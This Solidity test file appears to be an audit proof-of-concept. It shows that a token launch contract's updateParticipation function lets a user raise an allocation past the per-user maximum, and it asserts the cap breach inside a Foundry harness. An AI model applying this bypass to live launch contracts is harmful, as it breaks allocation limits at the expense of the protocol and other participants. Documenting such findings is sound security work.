// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_191_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        bytes32 groupId = bytes32("group2");
        bytes32 p1 = bytes32("p1");
        bytes32 p2 = bytes32("p2");
        bytes32 userId = bytes32("user1");
        uint256 max = 102e18;

        _createGroup(groupId, max);
        _participate(groupId, p1, userId, 99e18);

        bytes memory data = _updateCalldata(groupId, p1, p2, userId, 103e18);

        vm.startPrank(user1);
        bool ok = _bypass("updateParticipation exceeds maxTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(p2);
        assertGt(info.tokenAmount, max, "max not breached");
    }

    function _createGroup(bytes32 groupId, uint256 max) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 0,
            maxTokenAmountPerUser: max,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.startPrank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate(bytes32 groupId, bytes32 pid, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: pid,
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateCalldata(bytes32 groupId, bytes32 prevPid, bytes32 newPid, bytes32 userId, uint256 tokenAmount)
        private
        view
        returns (bytes memory)
    {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            prevLaunchParticipationId: prevPid,
            newLaunchParticipationId: newPid,
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));
        return abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);
    }
}
